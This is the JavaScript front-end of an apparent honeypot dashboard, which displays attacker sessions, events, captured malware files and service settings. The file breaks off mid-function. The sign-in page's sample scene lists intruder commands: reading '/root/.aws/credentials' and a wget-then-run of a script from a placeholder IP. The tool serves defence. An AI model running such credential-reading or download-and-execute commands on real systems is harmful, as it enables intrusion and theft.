"use strict";
// Every value from the API is attacker-influenced. h() only ever creates text nodes and
// attributes; there is no innerHTML anywhere in this file, and there must never be.
const h = (tag, props, ...kids) => {
  const e = document.createElement(tag);
  for (const [k, v] of Object.entries(props || {})) {
    if (v === undefined || v === null || v === false) continue;
    if (k.startsWith("on")) e.addEventListener(k.slice(2), v);
    else if (k === "value" || k === "checked" || k === "disabled") e[k] = v;
    else e.setAttribute(k, v === true ? "" : v);
  }
  for (const c of kids.flat(3)) if (c !== null && c !== undefined && c !== false) e.append(c instanceof Node ? c : String(c));
  return e;
};
const svg = (tag, props, ...kids) => { const e = document.createElementNS("http://www.w3.org/2000/svg", tag); for (const k in props) e.setAttribute(k, props[k]); e.append(...kids); return e; };
const app = document.getElementById("app");
const NAMES = {ssh: "SSH", http: "HTTP", ftp: "FTP", telnet: "Telnet", mysql: "MySQL", mssql: "MSSQL", rdp: "RDP", vnc: "VNC", redis: "Redis", elasticsearch: "Elasticsearch", docker: "Docker API", smb: "SMB", adb: "Android ADB", ollama: "Ollama", mcp: "MCP", console: "Console", central: "Central server"};
const SERVICES = Object.keys(NAMES).filter(n => n !== "console" && n !== "central");
const KINDS = {connection: "Connection", auth: "Login attempt", login: "Logged in", command: "Command", attack: "Attack", payload: "File", honeytoken: "Decoy used", info: "Detail", system: "Honeypot"};
const LEVELS = {low: "Low", medium: "Medium", high: "High"};
let timer = 0, gen = 0, dirty = false;

function toast(msg, bad) {
  const t = document.getElementById("toast");
  t.textContent = msg; t.className = "on" + (bad ? " bad" : "");
  clearTimeout(toast.t); toast.t = setTimeout(() => t.className = "", bad ? 9000 : 3500);
}
async function api(path, method, body) {
  let r;
  try { r = await fetch("/api/" + path, {method: method || "GET", headers: method ? {"X-Jebakan": "1", "Content-Type": "application/json"} : {}, body: method ? JSON.stringify(body || {}) : undefined}); }
  catch { throw new Error("Cannot reach the honeypot. Check that it is still running."); }
  const j = await r.json().catch(() => ({}));
  if (r.status === 401 && path !== "login") { signIn(); throw new Error("Your session ended. Sign in again."); }
  if (!r.ok) throw new Error(j.error || "Request failed (" + r.status + ")");
  return j;
}
const act = (fn, ok) => async ev => {
  const b = ev && ev.currentTarget; if (b && b.tagName === "BUTTON") b.disabled = true;
  try { await fn(); if (ok) toast(ok); } catch (e) { toast(e.message, true); }
  if (b && b.isConnected) b.disabled = false;
};
const two = n => String(n).padStart(2, "0");
const clock = ts => { const d = new Date(ts * 1000); return two(d.getHours()) + ":" + two(d.getMinutes()) + ":" + two(d.getSeconds()); };
const when = ts => { const d = new Date(ts * 1000), n = new Date(); return d.toDateString() === n.toDateString() ? clock(ts) : d.toLocaleDateString(undefined, {month: "short", day: "numeric"}) + " " + clock(ts); };
const span = s => s < 60 ? Math.round(s) + "s" : s < 3600 ? Math.floor(s / 60) + "m " + Math.round(s % 60) + "s" : Math.floor(s / 3600) + "h " + Math.floor(s % 3600 / 60) + "m";
const size = n => n < 1024 ? n + " B" : n < 1048576 ? (n / 1024).toFixed(1) + " KB" : (n / 1048576).toFixed(1) + " MB";
const place = g => g && g.country ? [g.city, g.country].filter(Boolean).join(", ") : "";
const kind = k => h("span", {class: "k k-" + k}, KINDS[k] || k);
const src = r => h("a", {href: "#/sessions?ip=" + encodeURIComponent(r.ip), class: "m"}, r.ip);
const table = (heads, rows, empty) => rows.length ? h("div", {class: "scroll"}, h("table", null, h("thead", null, h("tr", null, heads.map(x => h("th", {class: x[0] === "#" ? "num" : ""}, x.replace("#", ""))))), h("tbody", null, rows))) : h("p", {class: "empty"}, empty);
const row = (href, ...c) => h("tr", {class: "go", tabindex: 0, onclick: e => { if (!e.target.closest("a,button")) location.hash = href; }, onkeydown: e => { if (e.key === "Enter" && e.target === e.currentTarget) location.hash = href; }}, c);
const opt = (v, label, cur) => h("option", {value: v, selected: v === cur}, label);

/* ---- frame ---- */
const ICONS = {
  overview: "M4 20V4M4 20h16M8 16v-4M12 16V8M16 16v-6M20 16V6", sessions: "M4 5h16a1 1 0 0 1 1 1v12a1 1 0 0 1-1 1H4a1 1 0 0 1-1-1V6a1 1 0 0 1 1-1zM7 9l3 3-3 3M13 15h4",
  events: "M8 6h13M8 12h13M8 18h13M3.5 6h.01M3.5 12h.01M3.5 18h.01", files: "M6 3h8l5 5v12a1 1 0 0 1-1 1H6a1 1 0 0 1-1-1V4a1 1 0 0 1 1-1zM14 3v5h5",
  services: "M4 4h16v7H4zM4 13h16v7H4zM8 7.5h.01M8 16.5h.01", deception: "M12 3 4 6v6c0 5 3.4 8.3 8 9 4.6-.7 8-4 8-9V6l-8-3zM9 12l2 2 4-4",
  settings: "M4 7h9M17 7h3M4 17h3M11 17h9M15 9a2 2 0 1 0 0-4 2 2 0 0 0 0 4zM9 19a2 2 0 1 0 0-4 2 2 0 0 0 0 4z", out: "M15 4h3a2 2 0 0 1 2 2v12a2 2 0 0 1-2 2h-3M10 17l-5-5 5-5M5 12h11"};
const icon = n => svg("svg", {class: "i", viewBox: "0 0 24 24", "aria-hidden": "true"}, svg("path", {d: ICONS[n]}));
const emblem = () => h("span", {class: "tile"}, h("img", {src: "/img/emblem.png", alt: "", width: 133, height: 130}));
const PAGES = [["overview", "Overview"], ["sessions", "Sessions"], ["events", "Events"], ["files", "Captured files"], ["services", "Services"], ["deception", "Deception"], ["settings", "Settings"]];
function frame(page, ...body) {
  const nav = h("nav", {"aria-label": "Main"}, h("a", {class: "brand", href: "#/overview", "aria-label": "Jebakan by Red Cell Security"}, emblem(), h("span", {class: "mark"}, "Jebakan")), h("span", {class: "host"}, frame.host || ""),
    PAGES.map(([id, l]) => h("a", {class: "to", href: "#/" + id, "aria-current": id === page ? "page" : null}, icon(id), l)),
    h("button", {onclick: act(async () => { await api("logout", "POST"); signIn(); })}, icon("out"), "Sign out"));
  app.replaceChildren(h("div", {class: "shell"}, nav, h("main", null, body)));
}
// What an intruder types and what the operator gets for it. Fixed text.
const SCENE = [["root / toor", "The login is accepted and recorded"], ["cat /root/.aws/credentials", "The keys are planted. Using them raises an alert"], ["wget http://203.0.113.9/x.sh; sh x.sh", "The file is stored for analysis and never runs"]];
// A page left open across a restart may be older than the honeypot. Opening the new link in that tab changes
// only the fragment, which does not load anything, so the page reloads itself. Returns true when it does.
let run_ = null;
const stale = run => { if (run && run_ && run !== run_) { dirty = false; location.reload(); return true; } run_ = run || run_; return false; };
async function signIn(problem) {
  clearTimeout(timer); const my = ++gen; dirty = false;
  const {method, run} = await api("login").catch(() => ({})); if (my !== gen || stale(run)) return;
  const pw = method === "password";
  const p = h("input", {id: "p", type: "password", autocomplete: "current-password"}), err = h("p", {class: "hot", role: "alert"}, problem || "");
  app.replaceChildren(h("div", {class: "auth"},
    h("main", {class: "enter"}, h("img", {class: "logo", src: "/img/logo.png", alt: "Red Cell", width: 480, height: 844}), h("h1", {class: "mark"}, "Jebakan"), h("p", {class: "tag"}, "Honeypot by Red Cell Security"),
      h("form", {class: "signin", onsubmit: async e => { e.preventDefault(); err.textContent = ""; try { await api("login", "POST", {secret: pw ? p.value : p.value.split("#token=").pop()}); route(); } catch (x) { err.textContent = x.message; p.select(); } }},
        h("label", {for: "p"}, pw ? "Password" : "Access token"), p, err, h("button", {class: "pri"}, "Sign in"),
        h("p", {class: "hint"}, pw ? "Forgot it? Run jebakan.py --new-token on the honeypot." : "Open the link Jebakan printed when it started, or paste it here. Each restart prints a new one."))),
    h("aside", {class: "scene", "aria-hidden": "true"}, h("h2", null, "Let them in. See everything they do."), h("ol", null, SCENE.map(([c, t]) => h("li", null, h("code", null, c), h("span", null, t)))))));
  p.focus();
}
// The link printed at startup is /#token=... A fragment is never sent to a server, and it is dropped from the address bar and history here.
async function useLink() {
  if (stale((await api("login").catch(() => ({}))).run)) return false;      // the reload picks the link up again
  const secret = location.hash.slice(7);
  history.replaceState(null, "", location.pathname + "#/overview"); at_ = location.hash;
  try { await api("login", "POST", {secret}); } catch (e) { signIn(e.message); return false; }
  return true;
}
async function route() {
  clearTimeout(timer); dirty = false;
  if (location.hash.startsWith("#token=") && !await useLink()) return;
  const my = ++gen, [path, qs] = (location.hash.slice(2) || "overview").split("?"), parts = path.split("/").map(decodeURIComponent), q = new URLSearchParams(qs || "");
  const v = {overview, sessions, events, files, services, deception, settings}[parts[0]] || overview;
  const draw = async first => {
    try { const live = await v(parts.slice(1), q, () => my === gen, first); if (live && my === gen) timer = setTimeout(() => draw(false), live); }
    catch (e) { if (my !== gen) return; if (first) frame(parts[0], h("p", {class: "note"}, e.message), h("button", {onclick: route}, "Try again")); else { toast(e.message, true); timer = setTimeout(() => draw(false), 10000); } }
  };
  await draw(true);
}
const go = (page, q) => { const s = new URLSearchParams([...Object.entries(q)].filter(x => x[1])).toString(); location.hash = "#/" + page + (s ? "?" + s : ""); };

/* ---- overview ---- */
function strip(b) {
  const g = svg("svg", {class: "strip", viewBox: "0 0 480 30", preserveAspectRatio: "none", role: "img", "aria-label": "Activity over the last 24 hours"}, svg("line", {x1: 0, x2: 480, y1: 29.5, y2: 29.5}));
  for (const [i, [c, l, x]] of Object.entries(b || {})) {
    const t = c + l + x; if (!t) continue;
    const ht = Math.min(28, 5 + Math.log2(t) * 4.5), px = i * 5;
    g.append(svg("rect", {class: x ? "h" : l ? "l" : "c", x: px, y: 29 - ht, width: 4, height: ht}, svg("title", {}, c + " connections, " + l + " logins, " + x + " decoys or files")));
  }
  return g;
}
async function overview(p, q, ok) {
  const [st, o] = await Promise.all([api("state"), api("overview")]); if (!ok()) return;
  frame.host = st.hostname;
  const run = (n, a) => act(async () => { try { await api("services/" + n + "/" + a, "POST"); } finally { if (ok()) await overview(p, q, ok); } }, NAMES[n] + (a === "stop" ? " stopped" : " started"));
  const fact = (n, l) => h("div", null, h("dt", null, l), h("dd", null, n.toLocaleString()));
  const bad = Object.entries(st.delivery), y = scrollY;
  const up = st.services.filter(s => s.running).length;
  frame("overview", h("div", {class: "hero"}, h("div", {class: "who"}, emblem(), h("div", null, h("h1", null, st.hostname), h("p", null, up + " of " + st.services.length + " services listening"))),
      h("dl", {class: "facts", "aria-label": "Last 24 hours"}, fact(o.totals.sources, "sources"), fact(o.totals.sessions, "sessions"), fact(o.totals.logins, "successful logins"), fact(o.totals.payloads, "files captured"))),
    st.central.enrolled && (st.central.revoked || st.central.error) ? h("p", {class: "note"}, "Central server: " + st.central.error) : null,
    bad.map(([k, v]) => h("p", {class: "note"}, "Not delivering to " + k + ": " + v)),
    st.dropped ? h("p", {class: "note"}, st.dropped + " events were dropped because they arrived faster than the disk could store them.") : null,
    h("section", null, h("h2", null, "Last 24 hours"), h("div", {class: "board"}, st.services.map(s => h("div", {class: "port" + (s.running ? "" : " off")},
      h("span", {class: "n"}, s.port), h("a", {class: "name", href: "#/services/" + s.name}, NAMES[s.name]), strip(o.strip[s.name]),
      h("span", {class: "st"}, s.running ? s.live ? h("span", {class: "live"}, s.live + " connected now") : "Listening" : h("span", {class: "dim"}, "Stopped")),
      h("span", {class: "acts"}, s.running ? h("button", {class: "sm", onclick: run(s.name, "stop")}, "Stop") : h("button", {class: "sm", onclick: run(s.name, "start")}, "Start")),
      s.error ? h("span", {class: "err"}, s.error) : null))),
      h("p", {class: "key"}, h("span", null, h("i", {class: "ic"}), "Connections"), h("span", null, h("i", {class: "il"}), "Someone logged in"), h("span", null, h("i", {class: "ih"}), "Decoy used or file captured"), h("span", null, "15 minutes per bar, now at the right"))),
    h("div", {class: "cols"},
      h("section", null, h("h2", null, "Alerts"), table(["Time", "Source", "What happened"], o.alerts.map(a => row(a.session ? "#/sessions/" + a.session : "#/sessions?ip=" + a.ip, h("td", {class: "t"}, when(a.ts)), h("td", null, src(a)), h("td", null, NAMES[a.service] + ": " + a.summary))), "No alerts yet.")),
      h("section", null, h("h2", null, "Busiest sources"), table(["Source", "Services", "#Events", "#Risk"], o.sources.map(s => row("#/sessions?ip=" + s.ip, h("td", null, src(s), h("div", {class: "dim"}, place(s.geo))), h("td", null, s.services.split(",").map(x => NAMES[x]).join(", ")), h("td", {class: "num"}, s.n), h("td", {class: "num"}, s.risk.toFixed(2)))), "Nobody has connected yet.")),
      h("section", null, h("h2", null, "Credentials tried"), table(["Username", "Password", "#Times"], o.credentials.map(c => h("tr", null, h("td", null, h("span", {class: "m"}, c.u === null ? "" : c.u)), h("td", null, c.p === null ? h("span", {class: "dim"}, "hash only") : c.p === "" ? h("span", {class: "dim"}, "empty") : h("span", {class: "m"}, c.p)), h("td", {class: "num"}, c.n))), "No login attempts yet.")),
      h("section", null, h("h2", null, "Shell commands"), table(["Command", "#Times"], o.commands.map(c => h("tr", null, h("td", null, h("span", {class: "m"}, c.command.slice(0, 200))), h("td", {class: "num"}, c.n))), "No commands yet."))));
  scrollTo(0, y); return 10000;
}

/* ---- sessions ---- */
async function sessions(p, q, ok) {
  if (p[0]) return session(p[0], ok);
  const f = {service: q.get("service"), ip: q.get("ip"), show: q.get("show")}, set = (k, v) => go("sessions", {...f, [k]: v});
  const load = before => api("sessions?" + new URLSearchParams([...Object.entries({...f, before})].filter(x => x[1])));
  const d = await load(); if (!ok()) return;
  const tr = s => row("#/sessions/" + s.id, h("td", {class: "t"}, when(s.start)), h("td", null, NAMES[s.service]), h("td", null, src(s), h("div", {class: "dim"}, place(s.geo))), h("td", null, s.authed ? h("span", {class: "k k-login"}, s.username || "in") : h("span", {class: "dim"}, s.username || "")), h("td", {class: "num"}, s.commands), h("td", {class: "num"}, s.live ? h("span", {class: "live"}, "live") : s.end ? span(s.end - s.start) : ""), h("td", {class: "num"}, s.risk.toFixed(2)));
  const t = table(["Started", "Service", "Source", "User", "#Commands", "#Length", "#Risk"], d.sessions.map(tr), f.ip || f.service || f.show ? "No sessions match." : "Nobody has connected yet. Try it yourself: ssh -p 2222 root@this-host");
  const more = h("button", {onclick: act(async () => { const n = await load(last); n.sessions.forEach(s => t.querySelector("tbody").append(tr(s))); if (n.sessions.length) last = n.sessions.at(-1).start; if (n.sessions.length < 100) more.remove(); })}, "Load older sessions");
  let last = d.sessions.length ? d.sessions.at(-1).start : 0;
  frame("sessions", h("div", {class: "top"}, h("h1", null, "Sessions"), h("span", {class: "sp"}),
    h("select", {"aria-label": "Show", onchange: e => set("show", e.target.value)}, opt("", "All sessions", f.show || ""), opt("active", "Ran something", f.show), opt("in", "Logged in", f.show)),
    h("select", {"aria-label": "Service", onchange: e => set("service", e.target.value)}, opt("", "Every service", f.service || ""), SERVICES.map(n => opt(n, NAMES[n], f.service))),
    h("input", {"aria-label": "Source address", placeholder: "Source address", value: f.ip || "", onchange: e => set("ip", e.target.value.trim())})), t, d.sessions.length === 100 ? more : null);
}
// Plays an asciicast. Handles what the fake shell prints: text, CR, LF, backspace and clear screen.
function player(cast) {
  const ev = cast.split("\n").slice(1).filter(Boolean).map(l => JSON.parse(l)), pre = h("pre", {class: "term", tabindex: 0}), at = h("span", {class: "dim"});
  let i = 0, run = 0, lines = [""], y = 0, x = 0;
  const reset = () => { i = 0; lines = [""]; y = x = 0; pre.textContent = ""; };
  const put = t => {
    if (t.includes("\x1b[2J")) { lines = [""]; y = x = 0; }
    for (const c of t.replace(/\x1b\[[0-9;]*[A-Za-z]/g, "")) {
      if (c === "\r") x = 0; else if (c === "\n") { y++; lines[y] ??= ""; } else if (c === "\b") x = Math.max(0, x - 1);
      else if (c >= " " || c === "\t") { lines[y] = lines[y].slice(0, x).padEnd(x) + c + lines[y].slice(x + 1); x++; }
    }
    if (lines.length > 2000) { const cut = lines.length - 2000; lines = lines.slice(cut); y -= cut; }
    pre.textContent = lines.join("\n") + "\u2588"; pre.scrollTop = pre.scrollHeight;
  };
  const step = () => {
    clearTimeout(run); run = 0;
    if (!pre.isConnected || i >= ev.length) { btn.textContent = "Play again"; return; }
    put(ev[i][2]); at.textContent = span(ev[i][0]) + " of " + span(ev.at(-1)[0]); i++;
    run = i < ev.length ? setTimeout(step, Math.min(1500, (ev[i][0] - ev[i - 1][0]) * 1000)) : setTimeout(step, 0);
  };
  const btn = h("button", {onclick: () => { if (run) { clearTimeout(run); run = 0; btn.textContent = "Resume"; } else { if (i >= ev.length) reset(); btn.textContent = "Pause"; run = 1; step(); } }}, "Pause");
  return [h("div", {class: "bar"}, btn, h("button", {onclick: () => { clearTimeout(run); while (i < ev.length) put(ev[i++][2]); run = 0; at.textContent = ""; btn.textContent = "Play again"; }}, "Skip to end"), at), pre, () => { run = 1; step(); }];
}
function line(e) {
  if (e.kind === "output") return ["out", e.data.text.replace(/\n$/, "") + (e.data.size > e.data.text.length ? "\n[" + size(e.data.size) + " in total]" : "")];
  const d = e.data, s = x => typeof x === "string" ? x : JSON.stringify(x);
  if (e.kind === "command" || e.kind === "attack" && d.method) {
    let t = d.query || (d.method ? d.method + " " + d.target : e.command);
    if (e.command.startsWith("smb_") && d.query) t = e.command.slice(4).replace(/_/g, " ") + " " + t;
    const more = [d.tool, d.model, d.tools && d.tools.length ? "tools: " + d.tools.join(", ") : "", d.result, d.service && "service " + d.service].filter(Boolean).map(s).join("; ");
    if (more) t += (t.includes("\n") ? "\n[" : "  [") + more + "]";
    if (d.form) t += "\n" + Object.entries(d.form).map(([k, v]) => k + "=" + v).join("&"); else if (d.body) t += "\n" + d.body;
    return [e.kind === "attack" ? "bad" : "cmd", t + (d.attack_types ? "\n[" + d.attack_types.join(", ") + "]" : "")];
  }
  if (e.command === "login_attempt") return [d.success ? "login" : "sys", "login " + s(d.username ?? "") + " / " + (d.password ?? "(hash) " + (d.hash || "")) + (d.success ? "  accepted" : "  rejected")];
  if (e.command === "login_success") return ["login", "logged in as " + (d.username || "(no user)")];
  const rest = Object.entries(d).map(([k, v]) => k + ": " + s(v)).join("  ");
  return [["attack", "payload", "honeytoken"].includes(e.kind) ? "bad" : "sys", e.command.replace(/_/g, " ") + (rest ? "  " + rest : "")];
}
async function session(id, ok) {
  const d = await api("sessions/" + encodeURIComponent(id)); if (!ok()) return;
  const s = d.session, old = document.querySelector(".term"), stick = !old || old.scrollTop + old.clientHeight > old.scrollHeight - 30, pos = old ? old.scrollTop : 0;
  const term = h("div", {class: "term m", tabindex: 0}, d.events.map(e => { const [c, t] = line(e); return h("div", {class: c}, h("time", null, e.kind === "output" ? "" : clock(e.ts)), h("span", null, t)); }));
  const play = act(async () => {
    const r = await fetch("/api/sessions/" + s.id + "/cast"); if (!r.ok) throw new Error("There is no recording of this session");
    clearTimeout(timer); const [bar, pre, go] = player(await r.text()); term.replaceWith(h("div", null, h("p", null, h("button", {onclick: route}, "Back to transcript")), bar, pre)); go();
  });
  frame("sessions", h("div", {class: "top"}, h("h1", null, NAMES[s.service] + " from " + s.ip), h("span", {class: "sp"}), d.recorded ? [h("button", {onclick: play}, "Replay"), h("a", {class: "btn", href: "/api/sessions/" + s.id + "/cast", download: true}, "Download recording")] : null, s.live ? h("button", {class: "warn", onclick: act(async () => { await api("kick/" + s.id, "POST"); }, "Disconnected")}, "Disconnect") : null),
    h("p", {class: "dim"}, "Started " + when(s.start) + (s.live ? ", still connected" : s.end ? ", lasted " + span(s.end - s.start) : "") + (place(s.geo) ? ". " + place(s.geo) + (s.geo.asn ? ", " + s.geo.asn : "") : "") + ". Source port " + s.port + "."),
    h("p", null, h("a", {href: "#/sessions?ip=" + s.ip}, "All sessions from this source")),
    term, d.captures.length ? h("section", null, h("h2", null, "Files captured"), table(["Name", "How", "#Size"], d.captures.map(c => row("#/files/" + c.sha256, h("td", null, h("span", {class: "m"}, c.name)), h("td", null, c.source), h("td", {class: "num"}, size(c.size)))), "")) : null);
  term.scrollTop = stick && s.live ? term.scrollHeight : pos;
  return s.live ? 2000 : 0;
}

/* ---- events ---- */
async function events(p, q, ok) {
  const f = {service: q.get("service"), kind: q.get("kind"), ip: q.get("ip"), q: q.get("q")}, set = (k, v) => go("events", {...f, [k]: v});
  const qs = x => new URLSearchParams([...Object.entries({...f, ...x})].filter(y => y[1]));
  const tr = e => row(e.session ? "#/sessions/" + e.session : "#/events", h("td", {class: "t"}, when(e.ts)), h("td", null, kind(e.kind)), h("td", null, NAMES[e.service] || e.service), h("td", null, e.ip === "system" ? "" : src(e)), h("td", null, h("span", {class: "m"}, line(e)[1].slice(0, 400))), h("td", {class: "num"}, e.risk.toFixed(2)));
  let d = (await api("events?" + qs())).events; if (!ok()) return;
  const t = table(["Time", "Type", "Service", "Source", "Detail", "#Risk"], d.map(tr), "No events match.");
  let first = d.length ? d[0].id : 0, last = d.length ? d.at(-1).id : 0;
  const more = h("button", {onclick: act(async () => { const n = (await api("events?" + qs({before: last}))).events; n.forEach(e => t.querySelector("tbody").append(tr(e))); if (n.length) last = n.at(-1).id; if (n.length < 100) more.remove(); })}, "Load older events");
  frame("events", h("div", {class: "top"}, h("h1", null, "Events"), h("span", {class: "sp"}),
    h("select", {"aria-label": "Type", onchange: e => set("kind", e.target.value)}, opt("", "Every type", f.kind || ""), Object.keys(KINDS).map(k => opt(k, KINDS[k], f.kind))),
    h("select", {"aria-label": "Service", onchange: e => set("service", e.target.value)}, opt("", "Every service", f.service || ""), SERVICES.map(n => opt(n, NAMES[n], f.service))),
    h("input", {"aria-label": "Search", type: "search", placeholder: "Search text", value: f.q || "", onchange: e => set("q", e.target.value)}),
    h("a", {class: "btn", href: "/api/events/export?" + qs(), download: true}, "Export")), t, d.length === 100 ? more : null);
  const poll = async () => { if (!ok()) return; try { if (first) { const n = (await api("events?" + qs({after: first}))).events; if (!ok()) return; if (n.length) { first = n[0].id; t.querySelector("tbody").prepend(...n.map(tr)); } } } catch { } if (ok()) timer = setTimeout(poll, 4000); };
  if (d.length) timer = setTimeout(poll, 4000);
}

/* ---- captured files ---- */
async function files(p, q, ok) {
  if (p[0]) {
    const d = await api("captures/" + p[0]); if (!ok()) return;
    return void frame("files", h("div", {class: "top"}, h("h1", null, "Captured file"), h("span", {class: "sp"}), h("a", {class: "btn", href: "/api/captures/" + p[0] + "/download", download: true}, "Download (live malware)")),
      h("p", {class: "m"}, "SHA-256 " + p[0]), h("p", {class: "dim"}, d.text ? "First 8 KB as text." : "First 1 KB as hex."), h("pre", {class: "term", tabindex: 0}, d.preview));
  }
  const d = await api("captures"); if (!ok()) return;
  frame("files", h("div", {class: "top"}, h("h1", null, "Captured files")), h("p", {class: "dim"}, "Uploads, dropped scripts and redirected output, stored by hash and never executed."),
    table(["Last seen", "Name", "How", "Sources", "#Size", "#Times", "SHA-256"], d.captures.map(c => row("#/files/" + c.sha256, h("td", {class: "t"}, when(c.last)), h("td", null, h("span", {class: "m"}, c.name)), h("td", null, c.source.replace(/,/g, ", ")), h("td", null, h("span", {class: "m"}, c.ips.split(",").slice(0, 3).join(" "))), h("td", {class: "num"}, size(c.size)), h("td", {class: "num"}, c.n), h("td", null, h("span", {class: "m"}, c.sha256.slice(0, 16))))), "No files captured yet."));
}

/* ---- forms, generated from the server's schema ---- */
const at = (o, path) => path.split(".").reduce((x, k) => x && x[k], o);
function rows(val, cols, blank, big) {
  const box = h("div", {class: "rows"}), get = [];
  const add = v => {
    const inp = cols.map(([k, l, t]) => t === "area" ? h("textarea", {"aria-label": l, placeholder: l, value: v[k] ?? "", spellcheck: "false"}) : h("input", {class: "m", "aria-label": l, placeholder: l, value: v[k] ?? "", type: t || "text", spellcheck: "false"}));
    const g = () => Object.fromEntries(cols.map(([k], i) => [k, inp[i].value])), n = inp.at(-1).tagName === "TEXTAREA" ? inp.pop() : null;
    const line = h("div", {class: big ? "big" : ""}, inp, h("button", {type: "button", class: "sm", onclick: () => { get.splice(get.indexOf(g), 1); line.remove(); dirty = true; }}, "Remove"), n);
    if (n) inp.push(n);
    get.push(g); btn.before(line);
  };
  const btn = h("button", {type: "button", class: "sm", onclick: () => { add(blank); dirty = true; }}, "Add");
  box.append(btn); (val || []).forEach(add);
  return [box, () => get.map(g => g())];
}
function field([key, type, label, help], val) {
  const id = "f-" + key.replace(/\W/g, "-"), [k, arg] = [type.split(":")[0], type.slice(type.indexOf(":") + 1)];
  let el, get;
  const simple = (e, g) => { el = e; get = g || (() => e.value); };
  if (k === "bool") { const c = h("input", {type: "checkbox", id, checked: !!val}); el = h("div", {class: "chk"}, c); get = () => c.checked; }
  else if (k === "int" || k === "port") simple(h("input", {id, type: "number", value: val, required: true}), () => Number(el.value));
  else if (k === "level") simple(h("select", {id}, Object.keys(LEVELS).map(l => opt(l, LEVELS[l], val))));
  else if (k === "choice") simple(h("select", {id}, arg.split("|").map(l => opt(l, {list: "Listed credentials only", after_n: "Accept after N failures", any: "Accept anything", none: "Reject everything"}[l] || l, val))));
  else if (k === "flags") { const cs = arg.split("|").map(x => [x, h("input", {type: "checkbox", checked: (val || []).includes(x)})]); el = h("div", {class: "chk"}, cs.map(([x, c]) => h("label", null, c, {login_success: "Successful login", honeytoken: "Decoy used", payload: "File captured", threshold: "Connection threshold"}[x]))); get = () => cs.filter(x => x[1].checked).map(x => x[0]); }
  else if (k === "list") simple(h("textarea", {id, rows: 4, value: (val || []).join("\n"), spellcheck: "false"}), () => el.value.split("\n").map(x => x.trim()).filter(Boolean));
  else if (k === "secret") simple(h("input", {id, type: "password", autocomplete: "new-password", placeholder: val && val.set ? "Saved. Type to replace it." : "Not set"}), () => el.value === "" ? null : el.value);
  else if (k === "creds") [el, get] = rows(val, [["username", "Username"], ["password", "Password"]], {});
  else if (k === "procs") [el, get] = rows(val, [["name", "Name"], ["pid", "PID", "number"]], {});
  else if (k === "files") [el, get] = rows(val, [["path", "Path, for example /etc/motd"], ["owner", "Owner"], ["mode", "Mode"], ["content", "Contents", "area"]], {owner: "root", mode: "0644"}, true);
  else if (k === "routes") [el, get] = rows(val, [["path", "Path, for example /status"], ["status", "Status", "number"], ["content_type", "Content type"], ["content", "Response body", "area"]], {status: 200, content_type: "text/html; charset=utf-8"}, true);
  else simple(h("input", {id, value: val ?? "", spellcheck: "false"}));
  const group = ["creds", "procs", "files", "routes", "flags"].includes(k);
  return [h("div", {class: "f"}, group ? h("span", {class: "lab"}, label) : h("label", {for: id}, label), h("div", null, el, help ? h("div", {class: "help"}, help) : null)), () => [key, get()]];
}
function form(schema, values, save, note, extra) {
  const fs = schema.map(s => field(s, at(values, s[0]))), btn = h("button", {class: "pri"}, "Save changes");
  return h("form", {class: "form", oninput: () => dirty = true, onsubmit: async e => { e.preventDefault(); btn.disabled = true; try { await save(Object.fromEntries(fs.map(f => f[1]()))); dirty = false; toast("Changes saved"); } catch (x) { toast(x.message, true); } btn.disabled = false; }},
    fs.map(f => f[0]), h("div", {class: "bar"}, btn, extra, note ? h("span", {class: "dim"}, note) : null));
}
async function services(p, q, ok) {
  const [c, st] = await Promise.all([api("config"), api("state")]); if (!ok()) return;
  const n = NAMES[p[0]] && p[0] !== "console" ? p[0] : "ssh", s = st.services.find(x => x.name === n);
  frame("services", h("div", {class: "top"}, h("h1", null, "Services")), h("div", {class: "split"},
    h("div", {class: "side"}, st.services.map(x => h("a", {href: "#/services/" + x.name, "aria-current": x.name === n ? "true" : null, class: x.running ? "" : "dim"}, NAMES[x.name]))),
    h("div", null, h("div", {class: "top"}, h("h2", null, NAMES[n] + (s.running ? " is listening on " + s.port : " is stopped")), h("span", {class: "sp"}),
      h("button", {class: "sm", onclick: act(async () => { try { await api("services/" + n + "/" + (s.running ? "stop" : "start"), "POST"); } finally { if (ok()) route(); } }, NAMES[n] + (s.running ? " stopped" : " started"))}, s.running ? "Stop" : "Start"), h("a", {class: "btn", href: "#/events?service=" + n}, "Events")),
      s.error ? h("p", {class: "note"}, s.error) : null,
      form(c.services[n], c.config.services[n], async v => { await api("services/" + n, "PUT", v); dirty = false; if (ok()) route(); }, s.running ? "Saving restarts this service and drops its connections." : ""))));
}
async function deception(p, q, ok) {
  const c = await api("config"); if (!ok()) return;
  const report = r => { const e = Object.entries(r.errors || {}); if (e.length) throw new Error("Saved, but not everything started. " + e.map(([k, v]) => NAMES[k] + ": " + v).join(" ")); };
  frame("deception", h("div", {class: "top"}, h("h1", null, "Deception")),
    h("section", null, h("h2", null, "Profiles"), h("p", {class: "dim"}, "A profile sets the host identity and banners and chooses which services run. Your credentials, ports and files stay as they are, and so does a name you set yourself."),
      c.profiles.map(x => h("div", {class: "prof"}, h("div", null, h("b", null, x.label), h("br"), x.about), h("button", {onclick: act(async () => { if (!confirm("Apply the " + x.label + " profile? Every open connection will drop.")) return; report(await api("profile/" + x.id, "POST")); toast("Profile applied"); route(); })}, "Apply")))),
    h("section", null, h("h2", null, "Host identity and files"), form(c.sections.deception, c.config.deception, async v => report(await api("section/deception", "PUT", v)), "Saving restarts running services and resets every source's filesystem.")));
}
async function settings(p, q, ok) {
  const c = await api("config"); if (!ok()) return;
  const T = [["name", "Honeypot name"], ["network", "Network"], ["alerts", "Alerts"], ["siem-server", "SIEM forwarding"], ["fetch", "Payload fetching"], ["storage", "Storage"], ["central", "Central server"], ["console", "Console"]], s = T.some(t => t[0] === p[0]) ? p[0] : "name", w = c.config.web;
  const kind = c.sign_in === "password" ? "password" : "access token", fresh = h("div", {role: "status"});
  const field = (label, ac) => { const el = h("input", {type: "password", "aria-label": label, autocomplete: ac}); return [el, h("div", {class: "f"}, h("span", {class: "lab"}, label), el)]; };
  const [cur, curRow] = field("Current " + kind, "current-password"), [n1, n1Row] = field("New password", "new-password"), [n2, n2Row] = field("New password again", "new-password");
  const usePassword = act(async () => {
    if (n1.value !== n2.value) throw new Error("The new passwords do not match");
    await api("access/password", "POST", {secret: cur.value, new: n1.value}); route(); toast("Password set. Sign in with it from now on.");
  });
  const useToken = act(async () => {
    if (!confirm("Create a new sign-in link? Your current " + kind + " stops working and other browsers are signed out.")) return;
    const r = await api("access/token", "POST", {secret: cur.value}); cur.value = "";
